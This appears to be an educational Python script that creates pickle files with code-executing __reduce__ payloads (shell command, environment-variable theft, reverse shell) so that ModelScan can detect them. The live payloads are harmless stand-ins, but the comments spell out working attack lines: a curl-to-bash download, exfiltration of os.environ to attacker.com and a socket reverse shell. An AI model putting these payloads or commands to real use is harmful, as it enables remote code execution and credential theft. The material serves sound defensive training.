#!/usr/bin/env python3
"""
Exercise 1, Task 2: Create a suspicious pickle file for scanning
Demonstrates the patterns ModelScan detects

⚠️ EDUCATIONAL PURPOSE ONLY
This creates a pickle containing patterns that WOULD execute malicious code
if loaded. The file is created for SCANNING ONLY - never load it!
"""

import pickle
import os
from pathlib import Path

OUTPUT_DIR = Path("./suspicious_models")


def print_header(text):
    print("\n" + "=" * 60)
    print(f"  {text}")
    print("=" * 60)


def print_section(text):
    print(f"\n--- {text} ---\n")


class MaliciousModel:
    """
    A class that exploits pickle's __reduce__ method.
    
    When pickle loads an object, it calls __reduce__ to reconstruct it.
    Attackers abuse this to execute arbitrary code during deserialization.
    
    THIS IS THE EXACT PATTERN used in real attacks on Hugging Face:
    - JFrog researchers found 100+ models using this technique
    - Code runs with the privileges of the loading process
    - Often used for credential theft, backdoors, cryptominers
    """
    
    def __reduce__(self):
        # This would execute 'echo' on Linux/Mac or print on Windows
        # In real attacks, this could be:
        # - os.system("curl attacker.com/malware.sh | bash")
        # - subprocess.call(["python", "-c", "import socket;..."])
        # - exec(compile(requests.get('evil.com/payload').text))
        return (os.system, ("echo 'MALICIOUS CODE WOULD EXECUTE HERE'",))


class DataExfiltrationModel:
    """
    Another malicious pattern: stealing environment variables
    Real attacks use this to steal API keys, credentials, tokens
    """
    
    def __reduce__(self):
        # Would send env vars to attacker's server
        # Real payload: requests.post('attacker.com', json=dict(os.environ))
        return (
            exec,
            ("import os; print('STEALING:', list(os.environ.keys())[:5])",)
        )


class ReverseShellModel:
    """
    Most dangerous pattern: establishing remote access
    Gives attacker interactive shell on the victim's system
    """
    
    def __reduce__(self):
        # Simulated - real version would connect to attacker's server
        shell_code = """
import socket
import subprocess
# Real attack: s=socket.socket(); s.connect(('attacker.com',4444))
# subprocess.call(['/bin/sh','-i'],stdin=s.fileno(),stdout=s.fileno())
print('REVERSE SHELL WOULD CONNECT TO ATTACKER')
"""
        return (exec, (shell_code,))


def create_suspicious_pickles():
    """Create pickle files containing malicious patterns"""
    print_section("Creating Suspicious Pickle Files")
    
    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    
    models = [
        ("command_execution.pkl", MaliciousModel(), 
         "Uses os.system() to run shell commands"),
        ("data_exfiltration.pkl", DataExfiltrationModel(),
         "Uses exec() to steal environment variables"),
        ("reverse_shell.pkl", ReverseShellModel(),
         "Uses exec() to establish remote access"),
    ]
    
    for filename, model, description in models:
        filepath = OUTPUT_DIR / filename
        
        # Create the pickle (SAFE - just serialization)
        with open(filepath, "wb") as f:
            pickle.dump(model, f)
        
        size = filepath.stat().st_size
        print(f"📁 Created: {filename}")
        print(f"   Size: {size} bytes")
        print(f"   Payload: {description}")
        print()
    
    print(f"✅ Created {len(models)} suspicious pickle files in {OUTPUT_DIR}/")


def explain_the_danger():
    """Explain why these patterns are dangerous"""
    print_section("Why These Patterns Are Dangerous")
    
    print("""
🔴 THE PICKLE VULNERABILITY

Python's pickle module can serialize ANY Python object, including objects
with custom deserialization logic. The __reduce__ method tells pickle
HOW to reconstruct an object - and attackers abuse this to run code.

When you run:
    model = torch.load("model.pt")  # Uses pickle internally!
    
Or:
    model = pickle.load(open("model.pkl", "rb"))

Python will execute whatever __reduce__() returns. The attacker's code
runs BEFORE you can inspect what was loaded.


🎯 REAL-WORLD ATTACKS (from Chapter 11):

"Security researchers at JFrog discovered multiple malicious models on 
Hugging Face containing embedded code that executed when models loaded,
affecting every system that downloaded them."

Attack types found in the wild:
• Credential stealers (AWS keys, API tokens, passwords)
• Cryptominers (hijacking GPU/CPU for mining)
• Backdoors (persistent remote access)
• Data exfiltration (sending files to attacker servers)


⚠️  NEVER LOAD UNTRUSTED PICKLE FILES

The files created by this script are SAFE to scan but DANGEROUS to load.
ModelScan detects these patterns WITHOUT loading the files.
""")


def show_next_steps():
    """Guide user to next task"""
    print_section("Next Steps")
    
    print("""
Now scan these files with ModelScan to see what it detects:

    python scan_suspicious_model.py

You'll see ModelScan identify:
• The dangerous operators (os.system, exec)
• The severity level (CRITICAL)  
• Why these patterns indicate malicious intent

This is exactly what ModelScan would catch if someone uploaded
a malicious model to Hugging Face and you tried to use it.
""")


def main():
    print_header("CREATING SUSPICIOUS PICKLE FILES")
    print("\n⚠️  EDUCATIONAL PURPOSE ONLY - DO NOT LOAD THESE FILES")
    
    create_suspicious_pickles()
    explain_the_danger()
    show_next_steps()
    
    print("=" * 60)
    print("  Files created successfully. Run scan_suspicious_model.py next.")
    print("=" * 60 + "\n")


if __name__ == "__main__":
    main()
